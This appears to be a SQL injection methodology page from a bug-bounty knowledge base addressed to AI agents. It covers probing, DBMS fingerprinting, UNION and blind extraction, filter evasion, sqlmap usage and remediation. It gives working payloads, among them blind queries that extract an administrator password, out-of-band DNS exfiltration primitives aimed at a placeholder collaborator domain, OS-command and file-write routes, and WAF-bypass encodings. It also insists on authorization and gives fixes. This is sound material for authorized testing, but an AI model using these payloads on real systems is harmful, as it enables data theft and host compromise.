---
class: sql-injection
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
last-refresh: "2026-12-15"
source: "authored to vault conventions; facts verified against upstream sources 2026-12-02; supplement 1 2026-12-15: MySQL versioned comments, engine error-channel vectors, timing/SQLite gap notes, sqlmap flag and tamper additions, product-CVE anchor — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "upstream facts: PortSwigger Web Security Academy (SQL injection, Blind SQL injection, UNION attacks, Examining the database, SQL injection cheat sheet; accessed 2026-12-02), sqlmap usage documentation (--technique BEUSTQ codes, --level/--risk, enumeration and tamper flags; accessed 2026-12-02); corpus: 54 writeup files (marker-gated; internal coverage ledger); dialect matrix (comment tokens, concatenation operators, version queries, conditional-error forms, time-delay functions, out-of-band primitives) verified against the PortSwigger cheat sheet; stacked-query driver policy cross-checked against driver documentation and SQL injection knowledge bases; supplement 1 2026-12-15: aw-junaid/bug-bounty SQL Injection.md and SQL-Injection.md cheatsheet (MIT; accessed 2026-12-15) — delta verified against NVD/MITRE CVE-2024-36840 and sqlmap usage documentation; additions-only"
---

# SQL Injection Methodology

Companion overview: [[sql-injection]]. Tools are named in prose; the
tools vault owns their reference pages. DBMS-specific post-exploitation
(SQL Server `xp_cmdshell`, PostgreSQL `COPY ... TO PROGRAM` and large-
object file write, MySQL `INTO OUTFILE`/UDF, Oracle PL/SQL and package
chains) continues in the corresponding units of the technology vault —
this methodology owns the class-generic path to the point where a forged
statement executes. NoSQL/document-store operator injection is a
separate grammar and a separate unit.

## 1. The SQL injection model in one page

The caller influences a value; the application concatenates it into a
SQL statement, and the DBMS parser reads part of it as query grammar.
An application returning rows is not a vulnerability. The finding is the
data-to-code boundary failure — caller input changed the statement's
structure. Work the chain in order: find the query, classify the
quoting context, confirm the parse break, fingerprint the DBMS, map the
channel, extract or escalate, defeat the filter, report the boundary.

### Where the money is (triage priority)

1. Read of data across the authorization boundary (other tenants'
   rows, credential/token columns, full table dumps).
2. Authentication bypass — the injection sits in the login or session
   lookup query.
3. Write/modify reach — the injection is in an `UPDATE`/`INSERT`/`DELETE`
   or stacked queries execute, enabling data tampering.
4. DBMS-to-host escalation — file read/write to a served path, or a
   command primitive (`xp_cmdshell`, `COPY ... TO PROGRAM`, UDF).
5. Blind/out-of-band-only reach — slower, but still a full read oracle;
   never dismissed as low impact on channel alone.

### Triage intake — answers that set the plan

Answer these before Phase 2; they decide which phases matter:

1. **Quoting context.** String-literal (inside `'...'`), numeric
   (unquoted operand), or identifier (`ORDER BY`/column/table position)?
   Decides what a confirming probe must contain and whether binding was
   even possible.
2. **Result channel.** Reflected (query output in the response), boolean
   (page differs on true/false), error (DB error text surfaces), time
   (only latency differs), or out-of-band only? Decides extraction
   method (Phase 2).
3. **DBMS and driver.** Oracle / SQL Server / PostgreSQL / MySQL /
   unknown, and does the driver run stacked statements? Decides dialect
   syntax and whether `;`-separated payloads execute.
4. **Execution privilege.** Low-privilege app account or DBA? Decides
   whether file and host primitives are even in reach.

### Scope discipline (applies to every phase)

- Single-request, low-volume probing; no automated mass extraction
  beyond what the customer agreed to. A character-by-character blind
  dump is high-volume — get sign-off before running one at scale.
- Read-only confirmation first. Never submit `OR 1=1` into a parameter
  that may reach an `UPDATE`/`DELETE` — the injected condition can match
  every row and cause data loss. Prove boolean control with a `SELECT`-
  side differential, not a write-side one.
- Demonstrate access with a bounded, non-destructive read (version,
  `current_user`, a single row count, one non-sensitive cell). Do not
  dump credential tables to "prove" impact — the readable schema and one
  redacted sample establish it.
- Never run stacked DDL/DML (`DROP`, `UPDATE`, `DELETE`), OS-command, or
  file-write primitives on a live target without explicit written
  authorization; describe the reachable capability instead.

## Phase 0 — Find the query

### 0.1 Parameters that reach a query

Intercept every request and flag inputs that plausibly become query
terms. Name lexicon to tag in a parameter inventory:

```
id pid uid user username email account
q query search filter name title category tag
sort order orderby order_by column col group groupby
page offset limit start count rows
from to date year status type state role
```

Classify each candidate by quoting context, because that dictates the
probe:

- **String context** — the value is quoted into `'...'`. Breakout
  needs a `'`.
- **Numeric context** — the value is an unquoted operand (`id=42`).
  Breakout needs no quote; arithmetic (`id=42-1` resolving to row 41)
  is a clean first signal.
- **Identifier context** — `ORDER BY`, column lists, table selectors,
  sort direction. Binding is impossible here; these are concatenated by
  design and are a priority surface.

### 0.2 Injection beyond the query string

- **JSON / XML / multipart bodies** — any field processed into SQL
  counts; the content type does not protect it. XML and JSON number
  fields are frequently unquoted numeric contexts.
- **HTTP headers used as keys** — tracking cookies, `X-Forwarded-For`,
  `User-Agent`, `Referer` written to or looked up in a table. These are
  classic blind-only, logged-then-queried surfaces.
- **Second-order sinks** — a username, display name, or imported record
  stored safely, then concatenated into a later query that trusts it.
  Register the value through one request, trigger the consuming query
  through another; the store response tells you nothing.
- **`ORDER BY` / sort features** — any UI column header that reorders
  results. The identifier context here cannot be parameterized and is
  under-tested.

### 0.3 Products and frameworks

If the target runs a known product with a query feature, grep its
advisory history for SQLi before testing generically — a named CVE with
a version gate is a faster, report-grade path. For ORM-backed custom
apps, look for the raw-fragment escape hatches (`.raw()`, `.extra()`,
string-built `order_by`, hand-assembled `IN (...)` lists, `LIKE`
concatenation) rather than the bound-parameter paths that dominate the
code.

### 0.4 First 15 minutes checklist

- Inventory every parameter, body field, and header-as-key candidate.
- Classify quoting context per candidate (string / numeric / identifier).
- Drop one safe parse-probe into each candidate in a single pass (1.1).
- Flag sort/pagination and second-order stores for identifier-context
  and stored testing.
- Fingerprint the product/framework for known SQLi CVEs.

## Phase 1 — Confirm with a probe

### 1.1 The parse-break probe (safe, read-side)

Confirm the parser — not the logic — reacts to syntax. Per context:

- **String context:** submit a lone `'`. Look for a 500, a DB error, a
  broken page, or a changed result. Then prove it is structural, not
  cosmetic, with a balanced pair: `'` breaks, `''` (or `' '` closing the
  literal) restores — the application behaves normally again only when
  the quote count is balanced. That differential is the parser talking.
- **Numeric context:** replace `id=42` with `id=42-0`, `id=43-1`,
  `id=42 OR 1=1` vs `id=42 OR 1=2`. Arithmetic that resolves
  (`43-1` → row 42) is a clean parse signal with no quote needed.
- **Identifier context (`ORDER BY`):** submit `ORDER BY 1` vs an
  out-of-range `ORDER BY 99999` and watch for an ordering change or a
  range error; a boolean oracle via `ORDER BY (CASE WHEN (1=1) THEN
  a_column ELSE another_column END)` confirms control without UNION.

Keep control and interpretation separate in the record: the field
originated caller-controlled (control); the value reached the query
builder after decoding (propagation); the parser reacted to its
structure (interpretation); the observed behaviour (effect); the binding
to the same request/object (attribution).

### 1.2 Channel decision table

The class is blind far more often than not. Classify the channel before
choosing an extraction method — each row establishes a different thing:

| Observed | Channel | Supports | Does not establish |
|---|---|---|---|
| Query output appears in the response | Reflected / UNION | Direct read of selected columns | That writes or other tables are reachable |
| Page content differs on a true vs false injected condition | Boolean-blind | A per-bit read oracle | Any in-band disclosure; extraction is slow |
| A DB error string surfaces (or a conditional error toggles the page) | Error-based | The parser error crosses back; fast fingerprinting and often data via `CAST`/type errors | That the full result set is readable |
| Only response latency changes with a conditional delay | Time-blind | A per-bit oracle with no content difference | That egress or error channels exist |
| An out-of-band DNS/HTTP interaction fires | OAST | The query executed and can carry data out-of-band | Which statement caused it until correlated |
| Nothing in-band, no interaction | Silent | Nothing yet — reconsider context, driver, or egress | That the surface is safe |

### 1.3 Out-of-band confirmation (when in-band is silent)

When the application runs the query asynchronously or suppresses every
in-band signal, trigger an out-of-band interaction. Generate an OAST
canary (Burp Collaborator, or a standalone server such as Interactsh)
and inject a DBMS-appropriate lookup primitive (2.5). Interpret the log
like the SSRF channel ladder:

- **DNS + HTTP interaction** — the query executed and reached your
  listener; with a data label in the subdomain, data is crossing too.
- **DNS-only interaction** — resolution occurred on the path; the HTTP
  leg may be egress-filtered. The code path still runs — extraction over
  DNS labels remains viable.
- **No interaction** — dead surface, filtered egress, wrong DBMS
  primitive, or a non-stacking driver blocking the trigger. An absent
  callback is not a clean bill of health.

DNS is usually the most reliable channel because production networks
commonly allow outbound resolution even when HTTP egress is blocked.

### 1.4 Fingerprint the DBMS

Before extraction, resolve the dialect — every later payload depends on
it. Cheapest tells, in order:

- **Concatenation / comment behaviour.** `'foo'` vs `'fo'||'o'`
  (Oracle/PostgreSQL), `'fo'+'o'` (SQL Server), `'fo' 'o'` or
  `CONCAT('fo','o')` (MySQL) — whichever returns the original value
  names the engine.
- **Version string.** `@@version` (SQL Server, MySQL), `version()`
  (PostgreSQL), `banner FROM v$version` (Oracle). Surface it through
  whatever channel you have (UNION cell, error, or boolean).
- **Dialect matrix** (verified against the PortSwigger cheat sheet):

| Need | Oracle | SQL Server | PostgreSQL | MySQL |
|---|---|---|---|---|
| String concat | `'a'\|\|'b'` | `'a'+'b'` | `'a'\|\|'b'` | `'a' 'b'` / `CONCAT('a','b')` |
| Line comment | `--` | `--`, `/* */` | `--`, `/* */` | `-- ` (trailing space) / `#` / `/* */` |
| Version | `SELECT banner FROM v$version` | `SELECT @@version` | `SELECT version()` | `SELECT @@version` |
| Substring | `SUBSTR(s,i,n)` | `SUBSTRING(s,i,n)` | `SUBSTRING(s,i,n)` | `SUBSTRING(s,i,n)` |
| List tables | `all_tables` | `information_schema.tables` | `information_schema.tables` | `information_schema.tables` |
| List columns | `all_tab_columns` | `information_schema.columns` | `information_schema.columns` | `information_schema.columns` |
| Conditional error | `CASE WHEN (C) THEN TO_CHAR(1/0) ELSE NULL END FROM dual` | `CASE WHEN (C) THEN 1/0 ELSE NULL END` | `1=(SELECT CASE WHEN (C) THEN 1/(SELECT 0) ELSE NULL END)` | `IF(C,(SELECT table_name FROM information_schema.tables),'a')` |
| Time delay | `dbms_pipe.receive_message(('a'),10)` | `WAITFOR DELAY '0:0:10'` | `pg_sleep(10)` | `SLEEP(10)` |
| Requires `FROM dual` on bare `SELECT` | yes | no | no | no |

## Phase 2 — Map the capability / escalate

### 2.1 UNION read (in-band)

When query output is reflected, UNION appends your own result set. Two
requirements: the injected `SELECT` must return the **same number of
columns**, and the types must be **compatible** with the original.

- **Column count — two methods.** Increment `ORDER BY 1-- `,
  `ORDER BY 2-- ` ... until the position is out of range (the error
  names the count); or increment `UNION SELECT NULL-- `,
  `UNION SELECT NULL,NULL-- ` ... until the error stops. `NULL` is used
  because it is type-compatible with any column.
- **Find a string-capable column.** Place a marker one position at a
  time: `UNION SELECT 'a',NULL,NULL-- `, then `NULL,'a',NULL`, etc. The
  position that renders the marker takes string data; an incompatible
  one errors (e.g. "converting the varchar value 'a' to data type int").
- **Pack multiple values into one column** with the dialect concat
  operator and a separator you can parse:
  `UNION SELECT username||'~'||password FROM users-- ` (Oracle/Postgres).
- **Oracle** requires a `FROM`: use `FROM dual` (`UNION SELECT NULL FROM
  dual-- `). **MySQL** needs the `-- ` trailing space or `#`.

### 2.2 Examine the database

With any read channel, enumerate structure before data:

- Version (2.1/1.4 matrix) to confirm dialect and privilege context.
- Tables: `SELECT * FROM information_schema.tables` (most), `all_tables`
  (Oracle).
- Columns: `SELECT * FROM information_schema.columns WHERE
  table_name='<table>'` (most), `all_tab_columns` (Oracle, default
  upper-case identifiers).
- `current_user`, current database, and a DBA check (next) to bound what
  escalation is possible.

### 2.3 Blind extraction (boolean)

When only a true/false page difference is available, build a per-bit
oracle with `SUBSTRING` and comparison. Prove the oracle first —
`' AND '1'='1` (true page) vs `' AND '1'='2` (false page) — then walk
each character:

```
' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)>'m
' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)>'t
' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='s
```

Binary-search each position (`>`/`<`) rather than linear scanning to cut
request volume. `SUBSTRING` is `SUBSTR` on Oracle (1.4 matrix).

### 2.4 Blind extraction (error and time)

- **Conditional error** — when behaviour does not change on the boolean
  but an error does. Make the DB error only when the condition is true:
  `' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a` errors;
  `(1=2)` does not. Wrap the `SUBSTRING` comparison in the condition.
  `CAST((SELECT secret) AS int)` forces the value into an integer-
  conversion error that *prints the value* — a fast read when errors are
  verbose and a character limit blocks boolean pages.
- **Conditional time delay** — when errors are caught gracefully. SQL
  executes synchronously, so a conditional delay delays the response:
  `'; IF (1=2) WAITFOR DELAY '0:0:10'-- ` (no delay) vs `(1=1)` (10 s),
  on SQL Server; use the 1.4 matrix function for other engines. Baseline
  every measurement against a no-delay repeat — DNS latency, worker
  queues, and rate limiting all masquerade as a delay.

### 2.5 Out-of-band extraction

When every in-band channel is dead, carry data out over DNS. The
trigger primitive is DBMS-specific (verified against the cheat sheet):

- **SQL Server:** `exec master..xp_dirtree '//<label>.COLLABORATOR-DOMAIN/a'`
  — the label becomes the leftmost DNS subdomain; concatenate a
  subquery result into it to exfiltrate (`'//'+@p+'.COLLABORATOR-DOMAIN/a'`).
- **Oracle:** `UTL_INADDR.get_host_address('COLLABORATOR-DOMAIN')` (needs
  privileges on patched installs), or the XXE form via
  `EXTRACTVALUE(xmltype('...SYSTEM "http://COLLABORATOR-DOMAIN/"...'))`
  on unpatched installs.
- **PostgreSQL:** `copy (SELECT '') to program 'nslookup
  COLLABORATOR-DOMAIN'` (requires the privilege to use `COPY ... TO
  PROGRAM`).
- **MySQL:** `LOAD_FILE('\\\\COLLABORATOR-DOMAIN\\a')` — Windows hosts
  only (UNC path resolution), and gated by `secure_file_priv`.

### 2.6 Stacked queries and write reach

A trailing `;`-separated statement runs only where the driver permits
it (overview fact 2): SQL Server and PostgreSQL commonly execute it;
most MySQL PHP paths run only the first statement (batched execution
needs `mysqli_multi_query`); Oracle does not stack outside PL/SQL.
Confirm stacking with a *benign* side effect (a time delay issued as a
second statement) before claiming write capability — and never run DDL/
DML against a live target without written authorization. Where the
injection sits directly in an `UPDATE`/`INSERT`/`DELETE`, write reach
exists without stacking; treat the data-loss risk as real and probe
read-only.

### 2.7 DBMS-to-host escalation

Classify before claiming: database reach, then privilege
(`current_user`, DBA check), then the specific primitive. The
class-generic escalations, each owned per-engine by the technology
vault:

- **File read** — into a served or readable path, turning SQL output
  into a file-channel (MySQL `LOAD_FILE`, PostgreSQL large objects /
  `pg_read_file`, SQL Server `OPENROWSET`).
- **File write to a served path** — dropping a readable artifact into
  the webroot (MySQL `INTO OUTFILE`, PostgreSQL `COPY ... TO`).
- **Command execution** — SQL Server `xp_cmdshell`, PostgreSQL `COPY ...
  TO PROGRAM` or an untrusted-language function, MySQL UDF, Oracle
  PL/SQL/Java. Each is a second, separately-evidenced finding; reaching
  the primitive is not proof it executed.

SQL injection alone is not RCE; the chain runs through one of these
primitives plus the execution privilege to use it. "SQLi can lead to
RCE" is not a finding; "the injection runs as a DBA and `xp_cmdshell` is
enabled" is. Per-engine exploitation detail lives in the technology
vault's mssql, postgresql, mysql, and oracle units.

## Phase 3 — Defeat the filter

A blacklist, a WAF block, and a missing observable are not a safe sink.
The durable question is whether untrusted input reaches the parser as
grammar after every transformation. Each row is a parser/tool
disagreement:

| Filter family | Transformation | Example (placeholders) | Notes |
|---|---|---|---|
| Keyword blacklist (`SELECT`, `UNION`) | Inline comment split | `UN/**/ION SE/**/LECT` | Works where the SQL parser strips `/* */` but the filter matches whole words; MySQL/SQL Server/PostgreSQL |
| Keyword blacklist | Case variation | `SeLeCt`, `uNiOn` | SQL keywords are case-insensitive; defeats case-sensitive string filters |
| Keyword blacklist | Encoded keyword via a decode layer | `&#x53;ELECT` in XML, URL/double-URL encoding where a hop decodes | The decode happens server-side before the SQL parser; confirm a decode layer exists |
| Whitespace blacklist | Alternative whitespace / comments | `UNION/**/SELECT`, tab/newline (`%09`/`%0a`), `UNION(SELECT…)` | Parsers accept many separators the filter may not enumerate |
| Quote blacklist / stripping | Numeric context, no quote needed | `id=1 OR 1=1`, `0x...` hex literals, `CHAR()`/`CHR()` built strings | Numeric and identifier contexts never needed a quote; build strings without one |
| `OR`/`AND` blacklist | Symbol operators | `||` / `&&` (MySQL), `|` padded forms | Logical keywords have symbolic equivalents on some engines |
| Comment-token blacklist | Alternate terminator | balance the trailing quote instead of commenting (`'...' AND 'a'='a`) | Re-close the literal rather than truncating it |
| Deduplicating filter (`strip "union"`) | Nested keyword | `UNIunionON SELselectECT` | A single-pass strip re-forms the keyword after removal |
| WAF (layer 7) | Encoding families + sqlmap tamper scripts | URL, double-URL, unicode, comment-wrapping tampers | Depends on the number and order of decode layers; map it per target |

Order of attack: case/encoding → comment-split → whitespace → symbol
operators → numeric/no-quote rebuild → engine-specific. Record which
families die — that map is the filter's signature and tells you which
primitives survive for extraction. A failed family narrows the
implementation; it does not close the sink.

## Phase 4 — Report

### 4.1 Impact framing

State impact as a chain, not a severity row: **caller prerequisites →
violated boundary → affected resource → demonstrated consequence →
unverified dependencies.** The result channel is not the consequence —
a blind, time-only injection that reads a credentials table is critical;
a reflected error that exposes only the engine version is not. Name the
boundary the parser failure crossed, then the data or action it was
*evidenced* to reach.

Illustrative chains (format, not a scoring table):

- unauthenticated caller → string-context injection in the login query
  → authentication bypass demonstrated → critical
- authenticated low-privilege caller → boolean-blind read oracle →
  cross-tenant row read confirmed (one redacted sample) → high to
  critical on data sensitivity
- unauthenticated caller → numeric injection, time-only channel, app
  DB account → read oracle established, no write or host reach shown →
  high; escalation is a dependency, not a claim

Two triage discounts to pre-empt in the report text. "It's only blind"
— a blind boolean or time oracle is a *complete* read primitive; the
channel changes extraction speed, not what is reachable; state the table
and columns proven readable. "The error only shows the version" — if the
parser accepted your structure, the data-to-code boundary already
failed; report the breakout and the reachable schema, not just the
leaked string. If the program requests CVSS, record both score and
vector, and separate impact on the database from impact on systems
reached through it.

### 4.2 Evidence to capture

- The exact request, parameter, and quoting context; the balanced-pair
  differential that proves a parser reaction (not a logic change).
- The DBMS fingerprint and how it was derived.
- For blind channels: the true/false (or delay/no-delay) pair, baselined,
  with the oracle shown on a known value before any extraction.
- A bounded, non-destructive proof of reach (version, `current_user`, one
  row count, a single redacted cell) — never a full credential dump.
- For second-order: the write request/ID and the separate trigger
  request that executed the consuming query.

### 4.3 Remediation (report-grade)

**Primary fix — parameterized queries.** Bind every value; never
concatenate input into query text. This covers `WHERE`, `INSERT`, and
`UPDATE` *values*.

```python
# VULNERABLE — input concatenated into query structure
cur.execute("SELECT * FROM products WHERE category = '" + category + "'")
```

```python
# SECURE — value is bound, never parsed as grammar
cur.execute("SELECT * FROM products WHERE category = %s", (category,))
```

**Identifier contexts cannot be parameterized.** Table names, column
names, `ORDER BY` keys, and sort direction cannot be bound. Map the
caller's choice to a server-owned allowlist of exact identifiers:

```python
# VULNERABLE — identifier concatenated; binding is impossible here
cur.execute("SELECT * FROM users ORDER BY " + sort_col + " " + direction)
```

```python
# SECURE — caller selects a key; the server owns the SQL fragment
SORT_COLUMNS = {"name": "display_name", "joined": "created_at"}
column = SORT_COLUMNS.get(sort_key)
if column is None:
    abort(400)
direction = "DESC" if raw_dir == "desc" else "ASC"   # enum, not input
cur.execute(f"SELECT * FROM users ORDER BY {column} {direction}")
```

The query string must remain a hard-coded constant: it must never
contain variable data from any origin. Deciding case-by-case whether a
value is "trusted" and concatenating anyway is the mistake that produces
second-order injection — treat stored and imported data as untrusted at
the point it re-enters a query.

Supporting controls, never substitutes for binding: least-privilege
database accounts (the app account is not a DBA; disable `xp_cmdshell`,
restrict `secure_file_priv`/`COPY` program execution), ORM usage without
raw-fragment escape hatches, and WAF filtering as defence in depth only.
OWASP's SQL Injection Prevention guidance (parameterization, allowlisting
for identifiers, least privilege) is the control-side reference.

## Appendix — tool mapping (tools vault owns the pages)

- **sqlmap** — automated detection and exploitation. `--technique`
  selects from `BEUSTQ` (default): **B** boolean-based blind, **E**
  error-based, **U** UNION query, **S** stacked queries, **T** time-based
  blind, **Q** inline queries. `--level` (1–5) widens where it tests
  (cookies at ≥2, `User-Agent`/`Referer` at ≥3, `Host` at 5); `--risk`
  (1–3) adds heavier and write-capable payloads. Point it with `-u`
  (mark the point with `*`), `-r <request-file>`, or `-p <param>`.
  Enumerate with `--banner`, `--current-user`, `--current-db`,
  `--is-dba`, `--dbs`, `--tables`, `--columns`, `--dump`. `--tamper`
  applies evasion scripts; `--batch` runs non-interactively. `--sql-shell`,
  `--os-shell`, and `--os-cmd` drive post-exploitation — authorized,
  scoped targets only; record the exact revision, technique, and
  artifacts, and attribute execution before claiming impact.
- **Burp Scanner** — finds the majority of SQLi quickly across the
  attack surface; the first pass before manual work.
- **Burp Repeater / Intruder** — manual context classification, the
  balanced-pair differential, and scripted boolean/time extraction at
  defined positions.
- **Burp Collaborator / Interactsh** — out-of-band confirmation and DNS-
  channel exfiltration; retain the correlation identifier, timestamp, and
  protocol, and attribute the originating query before treating an
  interaction as proof.

## References

- PortSwigger Web Security Academy — SQL injection
  (https://portswigger.net/web-security/sql-injection), accessed
  2026-12-02.
- PortSwigger Web Security Academy — Blind SQL injection
  (https://portswigger.net/web-security/sql-injection/blind), accessed
  2026-12-02.
- PortSwigger Web Security Academy — SQL injection UNION attacks
  (https://portswigger.net/web-security/sql-injection/union-attacks),
  accessed 2026-12-02.
- PortSwigger Web Security Academy — Examining the database
  (https://portswigger.net/web-security/sql-injection/examining-the-database),
  accessed 2026-12-02.
- PortSwigger Web Security Academy — SQL injection cheat sheet
  (https://portswigger.net/web-security/sql-injection/cheat-sheet),
  accessed 2026-12-02.
- sqlmap usage documentation
  (https://github.com/sqlmapproject/sqlmap/wiki/Usage), accessed
  2026-12-02.

## Supplement (2026-12-15) — MySQL versioned comments, error-channel vectors, engine-gap notes, sqlmap flags

Source: aw-junaid/bug-bounty SQLi methodology and cheatsheet,
rewritten, additions-only. Both sources largely duplicate the phases
above — context classification, the channel decision table, UNION
mechanics, the dialect matrix, OOB triggers, and the filter-evasion
families. Seven deltas survived the diff; CVE-2024-36840 was verified
against its NVD/MITRE record, the sqlmap flags against the usage
documentation.

1. **MySQL versioned (executable) comments.** `/*!50000SELECT*/ ...`
   executes on MySQL when the server version is at or above the
   embedded number (50000 = 5.0.0) and is a plain comment on every
   other engine — simultaneously a keyword-hiding evasion (the banned
   keyword sits inside a comment as far as the filter sees) and a
   MySQL-vs-rest fingerprint. It composes into any keyword position
   (`/*!50000UNION*/ /*!50000SELECT*/`), and nested variants
   (`/*!12345UNION/*/*/`) survive filters that strip one comment
   layer.

2. **Error-channel vectors by engine.** 2.4's generic CAST trick has
   engine-native forms that print the value in the error text: MySQL
   `EXTRACTVALUE(1,concat(0x7e,(SELECT ...),0x7e))` and `UPDATEXML`
   (XPATH errors echo the concatenated string; 5.1+), plus the
   GTID/geometry family on 5.6+; SQL Server `1=CONVERT(int,(SELECT
   ...))` and `FOR XML PATH('')` concatenation; PostgreSQL
   `CAST((SELECT ...) AS int)`; Oracle `XMLType` and
   `CTXSYS.DRITHSX.SN` error forms. A verbose error channel turns
   per-bit blind extraction into one-shot reads.

3. **Timing when SLEEP is blocked.** Filters and WAFs blacklist the
   sleep primitives by name; the delay is still purchasable: MySQL
   `BENCHMARK(10000000,MD5('a'))` or a self-joined `COUNT(*)` over
   information_schema; PostgreSQL a `generate_series` cross join.
   These burn CPU rather than sleep — baseline generously and use the
   smallest delay that clears the noise floor.

4. **SQLite gap in the 1.4 matrix.** SQLite-backed endpoints
   (embedded products, mobile APIs) have no SLEEP primitive: time
   channel via heavy comparisons —
   `LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(50000000))))` — string
   concatenation is `||`, and the schema lives in `sqlite_master`
   rather than information_schema.

5. **sqlmap flags the appendix omits.** `--forms` parses and tests
   page forms directly; `--crawl` walks the app for injectable
   parameters; `--data` fixes the POST body (mark the target with
   `*`); `--cookie` carries the session; `--dbms` pins the engine;
   `--random-agent` rotates the User-Agent; `--threads`
   parallelises; `--check-waf` / `--identify-waf` fingerprint the WAF
   before you commit to a technique; `--search -C password,card`
   locates named columns database-wide; `--file-read` /
   `--file-write` / `--file-dest` drive the file channel;
   `--safe-url` with `--safe-freq` interleaves benign requests to
   survive lockout logic. Canonical tampers to try before custom
   ones: `space2comment` (spaces to `/**/`), `randomcase`, `between`
   (operator substitution), `chardoubleencode`.

6. **Cross-engine database enumeration.** The database list has
   engine-native sources beyond information_schema: `pg_database`
   (PostgreSQL), `master..sysdatabases` (SQL Server); once DBA reach
   is established, MySQL's `mysql.user` enumerates accounts directly.

7. **Advisory-verified product home.** Boelter Blue System Management
   1.3 — CVE-2024-36840: boolean, time-based, and UNION injection in
   `news_details.php?id`, `location_details.php?id`, and
   `services.php?section`. One product, three parameters, three
   channels — a worked instance of 1.2's channel table on a single
   codebase.
